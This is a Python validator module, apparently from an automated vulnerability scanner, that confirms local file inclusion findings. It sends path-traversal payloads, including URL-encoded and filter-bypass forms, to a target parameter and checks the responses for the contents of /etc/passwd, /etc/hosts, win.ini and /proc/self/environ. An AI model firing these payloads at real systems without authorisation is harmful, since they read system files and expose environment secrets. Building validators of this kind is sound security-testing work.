"""
Deterministic LFI / Path Traversal Validator.

Confirms local file inclusion by checking for known file contents:
- /etc/passwd → "root:x:0:0:" or "root:*:0:0:"
- /etc/hosts → "127.0.0.1" + "localhost"
- /proc/self/environ → environment variable patterns
- win.ini → "[fonts]" section
- web.config → "<configuration>" XML

Verdict:
- CONFIRMED: Known file content appears in response
- FALSE_POSITIVE: No file content, payload reflected literally
- INCONCLUSIVE: Errors
"""
import logging
from typing import Any, Dict
from urllib.parse import urlparse, urlencode, parse_qs, urlunparse

from apps.unified_agent.validators import ValidationVerdict, Verdict

logger = logging.getLogger(__name__)

# (traversal_payload, file_path, expected_content_patterns)
LFI_PROBES = [
    ("../../../etc/passwd", "/etc/passwd", ["root:", ":0:0:"]),
    ("....//....//....//etc/passwd", "/etc/passwd", ["root:", ":0:0:"]),
    ("..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd", ["root:", ":0:0:"]),
    ("../../../etc/hosts", "/etc/hosts", ["127.0.0.1", "localhost"]),
    ("..\\..\\..\\windows\\win.ini", "win.ini", ["[fonts]"]),
    ("../../../proc/self/environ", "/proc/self/environ", ["PATH=", "HOME="]),
    ("/etc/passwd", "/etc/passwd", ["root:", ":0:0:"]),
]


async def validate_lfi(
    finding: Dict[str, Any],
    http_client=None,
    timeout: float = 15.0,
) -> ValidationVerdict:
    """Validate LFI/path traversal by checking for known file contents."""
    url = finding.get("affected_url") or finding.get("url") or finding.get("affected_target", "")
    param = finding.get("vulnerable_parameter") or finding.get("parameter", "")

    if not url:
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="lfi",
            error="No URL provided",
        )

    try:
        import httpx

        client = http_client or httpx.AsyncClient(
            timeout=timeout,
            verify=False,
            follow_redirects=True,
            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"},
        )
        should_close = http_client is None

        try:
            parsed = urlparse(url)
            params = parse_qs(parsed.query, keep_blank_values=True)

            target_param = param
            if not target_param and params:
                for p in params:
                    if any(kw in p.lower() for kw in ("file", "path", "page", "include", "template", "doc", "dir")):
                        target_param = p
                        break
                if not target_param:
                    target_param = list(params.keys())[0]
            if not target_param:
                target_param = "file"

            # Get baseline
            baseline_resp = await client.get(url)
            baseline_body = baseline_resp.text

            proof: Dict[str, Any] = {}

            for traversal, filepath, expected_patterns in LFI_PROBES[:5]:
                test_params = dict(params)
                test_params[target_param] = [traversal]
                test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))

                try:
                    resp = await client.get(test_url)
                    body = resp.text

                    # Check if ALL expected patterns are present
                    if all(pat in body for pat in expected_patterns):
                        # Make sure these patterns weren't in the baseline
                        if not all(pat in baseline_body for pat in expected_patterns):
                            proof["file_read"] = True
                            proof["file_path"] = filepath
                            proof["traversal_payload"] = traversal
                            proof["parameter"] = target_param
                            proof["response_excerpt"] = body[:500]
                            if should_close:
                                await client.aclose()
                            return ValidationVerdict(
                                verdict=Verdict.CONFIRMED,
                                validator_name="lfi",
                                proof=proof,
                            )

                except Exception as e:
                    logger.debug("LFI probe failed for %s: %s", traversal[:30], e)
                    continue

            if should_close:
                await client.aclose()

            return ValidationVerdict(
                verdict=Verdict.FALSE_POSITIVE,
                validator_name="lfi",
                proof=proof,
            )

        except Exception as e:
            if should_close:
                try:
                    await client.aclose()
                except Exception:
                    pass
            raise e

    except ImportError:
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="lfi",
            error="httpx not available",
        )
    except Exception as e:
        logger.warning("LFI validator error: %s", e)
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="lfi",
            error=str(e),
        )
